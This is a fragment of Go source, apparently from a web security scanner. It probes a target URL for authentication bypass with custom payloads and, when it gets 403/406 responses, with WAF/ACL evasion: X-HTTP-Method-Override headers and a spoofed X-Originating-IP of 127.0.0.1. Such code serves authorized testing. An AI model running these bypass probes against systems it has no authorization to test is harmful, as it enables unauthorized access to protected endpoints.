			if st2, b2, h2, _, err2 := doSpecProbe(ctx, client, targetURL, "", "", cSpec); err2 == nil {
				trackAuthStatus(st2)
				hit := isAuthBypassHTTPProof(st2, h2, b2, method)
				probes = append(probes, ProbeResult{
					Name: "custom_auth_bypass", Injected: tok, Hit: hit,
					Detail: verdictText(hit, "自定义认证绕过载荷返回 2xx", "未绕过"),
				})
				if hit {
					return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "custom payload auth bypass"), wafBlockedAuth, rateLimitedAuth)
				}
			}
		}
	}
	// Adaptive path normalization + X-HTTP-Method-Override if WAF/ACL still returning 403/406
	if baseCode == http.StatusForbidden || baseCode == http.StatusNotAcceptable {
		for _, altVerb := range []string{"GET", "POST", "PUT", "PATCH"} {
			oSpec := deriveSpec(baseSpec, func(s *TargetSpec) {
				s.Method = http.MethodPost
				if s.Headers == nil {
					s.Headers = map[string]string{}
				}
				s.Headers["X-HTTP-Method-Override"] = altVerb
				s.Headers["X-Originating-IP"] = "127.0.0.1"
			})
			if st2, b2, h2, _, err2 := doSpecProbe(ctx, client, targetURL, "", "", oSpec); err2 == nil {
				trackAuthStatus(st2)
				hit := isAuthBypassHTTPProof(st2, h2, b2, http.MethodPost)
				probes = append(probes, ProbeResult{
					Name: "waf_acl_override_" + altVerb, Injected: "X-HTTP-Method-Override: " + altVerb, Hit: hit,
					Detail: verdictText(hit, "WAF/ACL 方法覆写绕过成功", "未绕过"),
				})
				if hit {
					return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "WAF ACL override auth bypass"), wafBlockedAuth, rateLimitedAuth)
				}
			}
		}
	}
	return finalizeResultFlags(joinProbes("auth_bypass", token, probes, "需多角色差异验证请配合 web_test_auth_matrix"), wafBlockedAuth, rateLimitedAuth)
}

func absDiff(a, b int) int {
	if a > b {
		return a - b
	}
	return b - a
}
